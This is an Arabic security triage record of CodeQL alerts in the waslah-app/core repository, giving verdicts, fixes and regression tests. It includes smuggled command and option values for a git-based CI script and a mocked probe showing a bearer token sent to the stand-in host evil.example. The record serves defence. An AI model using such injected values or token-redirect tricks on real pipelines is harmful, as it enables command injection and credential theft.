# فرز إنذارات CodeQL — `waslah-app/core` (2027-01-01)

**يحلّ محلّ:** `docs/governance/CODEQL_TRIAGE_2026-12-26.md` (يبقى للتاريخ). ويحلّ، لهذا المستودع، محلّ market#131.
**المصدر:** توجيه الجولة 13، المرحلة C، الخطوة 9: كل إنذار إمّا صحيح فيُصلح بطلب صغير مع اختبار ارتداد، وإمّا
إيجابي كاذب فيُرفض عبر الواجهة بسبب وتعليق يحيل إلى الدليل. ولا يُرفض إنذار دون حكم موثّق هنا.
**اللقطة:** `GET /repos/waslah-app/core/code-scanning/alerts?state=open`، قُرئت 2027-01-01: 13 إنذارًا مفتوحًا
(9 عالية، 4 متوسطة) على `main` عند `f362f66c7e2bbc9f2f80ffa16946409c95defd56`.

## المنهج

- قُرئت الشيفرة الحالية عند كل موقع (لا الحكم السابق وحده). حيث خالف الحكم الجديد حكم 2026-12-26 ذُكر السبب.
- **صحيح:** يُصلح بطلب مع اختبار يفشل قبل الإصلاح وينجح بعده. يُغلق الإنذار آليًا بتحليل `main` التالي.
- **إيجابي كاذب / شيفرة اختبار:** يُرفض بـ`false positive` أو `used in tests` بتعليق (≤280 حرفًا) يحيل إلى هذا الملف.
- الرفض ينفّذه المنفّذ `vvxuu`. أي رفض يمكن إعادة فتحه من الواجهة.

## الملخّص

| الحكم | العدد | الإجراء |
| --- | --- | --- |
| صحيح | 5 (#2، #3، #4، #7، #13) | #2 بمحرّك doc-gate 1.1.0 (core#216)؛ #3 و#4 و#7 و#13 بطلب `sec/codeql-contract-registry-escape` |
| إيجابي كاذب | 6 (#6، #8، #9، #10، #11، #12) | رفض `false positive` |
| شيفرة اختبار | 2 (#1، #5) | رفض `used in tests` |
| **المجموع** | **13** | |

إضافةٌ لاحقة: 3 إنذاراتٍ أثارها core#216 (#18، #19، #20)، كلُّها إيجابي كاذب — انظر قسمَها أدناه. HIGH المفتوح بعد دمج core#216 وهذا الطلب: 0.

**تغيّر حكمان عن 2026-12-26:** #3 و#4 كانا «إيجابي كاذب» («خطأ مطابقة لا ثغرة»). القياس (FACT، محليًا):
حارس السجل يطابق المعرّف نمطًا. معرّف `market.review.r?ated.v1` غير موجود يُعدّ «موصولًا» لأن النمط يطابق
`"market.review.rated"` الحقيقي، فيمرّ الحارس دون تشخيص؛ ومعرّف فيه `(` يُسقط الحارس بـ`SyntaxError`. والسجل لا
يقيّد شكل المعرّف (القيد `^(core|move|market)\.[a-z_]+\.[a-z_]+$` في `envelope.schema.json` يسري وقت التشغيل
فقط). فالحارس يمكن أن يعطي حكمًا خاطئًا: صحيح، منخفض الخطورة.

## الإنذارات

| # | القاعدة | الموقع | الحكم | الدليل والإجراء |
| --- | --- | --- | --- | --- |
| [1](https://github.com/waslah-app/core/security/code-scanning/1) | `js/polynomial-redos` | `deploy/backup/kit/test/helpers.mjs:98` | شيفرة اختبار | محاكي S3 داخل الاختبار يحلّل ترويسة `authorization` لطلب يولّده الاختبار نفسه. لا يُشحن ولا يُشغَّل خارج `node --test`. رفض `used in tests`. |
| [2](https://github.com/waslah-app/core/security/code-scanning/2) | `js/regex-injection` | `tools/doc-gate/doc-gate.mjs:234` | صحيح | `--pr` يدخل `new RegExp` دون تحقّق (README §«المحرك 1.0.1»: `--pr '\d+'` يقبل قيد سجل لطلب آخر). الإصلاح في المحرك 1.1.0 (`--pr` عدد صحيح موجب وإلا الرمز 2). بصماته مثبّتة بـcore#215، والبايتات في core#216. يُغلق بدمجه. |
| [3](https://github.com/waslah-app/core/security/code-scanning/3) | `js/incomplete-sanitization` | `scripts/check-contract-registry.mjs:167` | صحيح | انظر أعلاه. الإصلاح: `escapeRegExp` يهرّب كل محارف التعبير. الاختبار `tests/contract-registry-regex-literal.test.ts`: 0/2 قبل، 2/2 بعد. |
| [4](https://github.com/waslah-app/core/security/code-scanning/4) | `js/incomplete-sanitization` | `scripts/check-contract-registry.mjs:168` | صحيح | مثل #3 في سطر `bus.subscribe`. الإصلاح والاختبار نفسهما. |
| [5](https://github.com/waslah-app/core/security/code-scanning/5) | `js/incomplete-sanitization` | `tests/http-header-declaration.test.ts:218` | شيفرة اختبار | ملف اختبار يبني تعبيرًا من أسماء ترويسات معلنة في المستودع. رفض `used in tests`. |
| [6](https://github.com/waslah-app/core/security/code-scanning/6) | `js/incomplete-multi-character-sanitization` | `tools/doc-gate/doc-gate.mjs:98` | إيجابي كاذب | `parseDeclaration` يحذف تعليقات HTML من كتلة doc-gate ليقرأ الحقول بتعابير ثابتة. الناتج لا يُعرض HTML ولا يُكتب في صفحة. كاتب الجسم هو صاحب الطلب الذي يملك الحقول أصلًا، فلا صلاحية تُكتسب. رفض `false positive`. |
| [7](https://github.com/waslah-app/core/security/code-scanning/7) | `js/file-system-race` | `deploy/backup/kit/adapters/file-snapshot.mjs:45` | صحيح | `statSync(raw)` ثم `openSync(raw)`: الحجم من مسار والقراءة من فتح ثانٍ. المجلد `mkdtemp` خاص فالخطورة منخفضة. الإصلاح: فتح ثم `fstatSync(fd)` داخل `try/finally`. الاختبار `deploy/backup/kit/test/codeql-7.test.mjs` بنيوي (السباق لا يُجدول حتميًا): يفشل قبل وينجح بعد. العُدّة 27/27 محليًا (PG18، age). |
| [8](https://github.com/waslah-app/core/security/code-scanning/8) | `js/file-access-to-http` | `tools/doc-gate/doc-gate.mjs:351` | إيجابي كاذب | `labelActor` يطلب `https://api.github.com/repos/${repo}/issues/${pr}/events` فقط: أصل ثابت، والقيمتان من ملف حدث المشغّل. لا تُرسل بيانات ملف إلى وجهة خارجية. رفض `false positive`. |
| [9](https://github.com/waslah-app/core/security/code-scanning/9) | `js/file-access-to-http` | `tools/doc-gate/integrity.mjs:561` | إيجابي كاذب | `api()` تُستدعى بمسارات `/repos/...` على `api.github.com`، أو بعنوان `rel="next"` من ترويسة `Link` التي أعادتها GitHub (`paged`، السطر 584). رفض `false positive`. |
| [10](https://github.com/waslah-app/core/security/code-scanning/10) | `js/http-to-file-access` | `tools/doc-gate/doc-gate.mjs:402` | إيجابي كاذب | الكتابة إلى `GITHUB_STEP_SUMMARY` الذي يحدّده المشغّل، بنصّ النتيجة داخل كتلة شيفرة. لا تنفيذ ولا مسار يتحكم به طرف. رفض `false positive`. |
| [11](https://github.com/waslah-app/core/security/code-scanning/11) | `js/http-to-file-access` | `tools/doc-gate/integrity.mjs:694` | إيجابي كاذب | مثل #10 لتقرير `doc-gate-integrity`. رفض `false positive`. |
| [12](https://github.com/waslah-app/core/security/code-scanning/12) | `js/regex/missing-regexp-anchor` | `scripts/integration-matrix.mjs:36` | إيجابي كاذب | `/^tool-\|\/v1\/tools\//` يصنّف معرّفات العقود إلى مجالات لجدول `docs/integration-matrix.md`. الفرع الثاني غير مرسّى عمدًا (يطابق مسار HTTP داخل المعرّف). لا حدّ أمني (لا تحقّق من أصل أو عنوان). رفض `false positive`. |
| [13](https://github.com/waslah-app/core/security/code-scanning/13) | `js/indirect-command-line-injection` | `scripts/check-roadmap.mjs:26` | صحيح | ``execSync(`git ${args}`)`` يمرّر `BASE_SHA`/`HEAD_SHA`/وسائط سطر الأوامر عبر الصدفة. الإصلاح: `execFileSync("git", [...])`. حالة جديدة في `check-roadmap.selftest.sh`: `BASE_SHA="<sha>;touch <marker>"` أنشأت الملف قبل الإصلاح (الخروج 0) وتُرفض بعده (الخروج 1، ولا ملف). |

## إنذاراتٌ أثارها core#216 (المحرك 1.1.0) — 2027-01-01

ظهرت على `refs/pull/216/merge` (الرأس `4bf154c5`) لأنّ أسطر `doc-gate.mjs` تغيّرت؛ الحكمُ نفسُه لنظائرها #2 و#8. رُفضت بالـAPI بتعليقٍ يذكر الدليل.

| # | القاعدة | الموضع | الحكم | الدليل | الإجراء |
| --- | --- | --- | --- | --- | --- |
| [18](https://github.com/waslah-app/core/security/code-scanning/18) | `js/regex-injection` | `tools/doc-gate/doc-gate.mjs:236` | إيجابي كاذب | `prNumber` يُفحص `^[1-9][0-9]*$` عند الدخول (:431، رفضٌ مغلق) ثمّ قبل `new RegExp` (:235)؛ لا يصل إلى التعبير إلا أرقامٌ عشرية. هذا إصلاحُ #2 نفسه. | رفض `false positive` |
| [19](https://github.com/waslah-app/core/security/code-scanning/19) | `js/file-access-to-http` | `tools/doc-gate/doc-gate.mjs:378` | إيجابي كاذب | المضيفُ ثابت `api.github.com`؛ المسارُ من `GITHUB_REPOSITORY` ورقمِ الطلبِ من ملفِّ `GITHUB_EVENT_PATH` الذي يكتبه المشغّل (رقمٌ موجبٌ مُتحقَّق). طلبُ `GET` للقراءة فقط؛ لا يُرسَلُ محتوى ملف. مثل #8. | رفض `false positive` |
| [20](https://github.com/waslah-app/core/security/code-scanning/20) | `js/file-access-to-http` | `tools/doc-gate/doc-gate.mjs:401` | إيجابي كاذب | مثل #19: `headArrival` يطلب `check-suites` للرأسِ من ملفِّ الحدث، والرأسُ يجب أن يُحلَّ في `git diff` أوّلاً (رفضٌ مغلق). `GET` فقط. | رفض `false positive` |

## تصحيح 2027-01-02 — #18 و#19 (المحرك 1.1.1)

- **#19 (`js/file-access-to-http`، `doc-gate.mjs:378`) — الحكم يتغيّر إلى «صحيح، منخفض».** حكم 2027-01-01 قال «المضيف ثابت `api.github.com`». هذا يصحّ للصفحة الأولى فقط: `fetchAllPages` يتبع رابط `Link: rel="next"` أيًّا كان مضيفه ويرسل إليه `Authorization: Bearer`. مسبار (FACT، محليًا): صفحة أولى تشير إلى `https://evil.example` فيُرسل الرمز إليه على 1.1.0. الخطورة منخفضة لأن الترويسة تأتي من GitHub عبر TLS، لكن الحكم المكتوب غير صحيح. الإصلاح: المحرك 1.1.1 يرفض أي أصل غير `https://api.github.com` قبل الطلب.
- **#18 (`js/regex-injection`، `:236`) — الحكم «إيجابي كاذب» يبقى صحيحًا، والمصدر أُزيل.** 1.1.1 لا يبني `RegExp` من `--pr`؛ يستعمل `mentionsPrNumber` (بحث نصّي).
- **#20 (`:401`):** المضيف ثابت فعلًا (`headArrival` يبني الرابط حرفيًا على `https://api.github.com`)، والحكم يبقى.
- **ملاحظة:** `integrity.mjs` (`paged`، السطر 584) يتبع `Link: rel="next"` بالطريقة نفسها بلا فحص مضيف، ويتوقف صامتًا بعد 20 صفحة. حكم #9 يعتمد على الافتراض نفسه. أُصلح في المدقّق 1.3.1 (#226 للبصمات ثم #227 للبايتات)، وصُحّح حكمه في `CODEQL_TRIAGE_2027-01-02.md`.

### مخرجات المسبار (FACT، محلي، Node v20.20.2، 2027-01-02)

`fetchAllPages` يُستدعى بدالة `fetch` مزيّفة تسجّل كل طلب، فلا يغادر الجهاز أي طلب. الصفحة الأولى تعيد `Link: <https://evil.example/x?page=2>; rel="next"`. `dg110.mjs` هو `doc-gate.mjs` على `origin/main` (`9dc0744a799622cca45a070c5799216bb73f66fc`)، و`dg111.mjs` هو الملف على هذا الفرع.

```
$ node probe.mjs ./dg110.mjs   # sha256 bf4aa77b106d7bbb470be3e3058adfd48001fb696113a241dd73cce2b4df8819
1.1.0 {"items":[]} [
  'https://api.github.com/x?page=1 auth=Bearer SECRET',
  'https://evil.example/x?page=2 auth=Bearer SECRET'
]
$ node probe.mjs ./dg111.mjs   # sha256 8f01f2c0384bcc49b9094933034fa1ee60d25a77199cfd7b99256a37566a2026
1.1.1 {"error":"رابط خارج https://api.github.com — لا يُرسل الرمز"} [ 'https://api.github.com/x?page=1 auth=Bearer SECRET' ]
```

السكربت:

```js
const mod = await import(process.argv[2]);
const calls = [];
const impl = async (url, init) => { calls.push(`${url} auth=${init?.headers?.authorization}`); const first = calls.length === 1;
  return { ok: true, status: 200, json: async () => [], headers: { get: (h) => (first && h.toLowerCase() === "link" ? '<https://evil.example/x?page=2>; rel="next"' : null) } }; };
const r = await mod.fetchAllPages("https://api.github.com/x?page=1", "SECRET", impl);
console.log(mod.ENGINE_VERSION, JSON.stringify(r), calls);
```

## ما بقي

- #2 يُغلق بدمج core#216. نسخ المحرك 1.1.0 إلى Market وMove Pro وTrust يغلق نظائره (market #49، move-pro #41،
  trust #1)، كلٌّ بطلبين (تثبيت البصمات ثم البايتات).
- **إضافة على #13 (ملاحظة المراجع LOW بعد core#220):** بعد نقل git إلى `execFileSync` بقي مرجعٌ يبدأ بـ`-` يصل إلى `git diff` خيارًا: `BASE_SHA=--output=<file>` كتب الملف وطبع البوابة «passed» (الخروج 0) على main `8766dd80`. الإصلاح في `sec/check-roadmap-option-refs`: رفض المرجع الذي يبدأ بـ`-` (الخروج 1) وحلّ المرجعين إلى SHA عبر `rev-parse --verify --end-of-options`. ثلاث حالات جديدة في `check-roadmap.selftest.sh` (19 حالة). ليس إنذار CodeQL مستقلًا؛ يُسجَّل هنا لأنه بقيّة الجذر نفسه.
- إنذارات #3 و#4 و#7 و#13 تُغلق آليًا بتحليل `main` بعد دمج طلب الإصلاح؛ يُتحقق من حالتها `fixed` بعد الدمج.
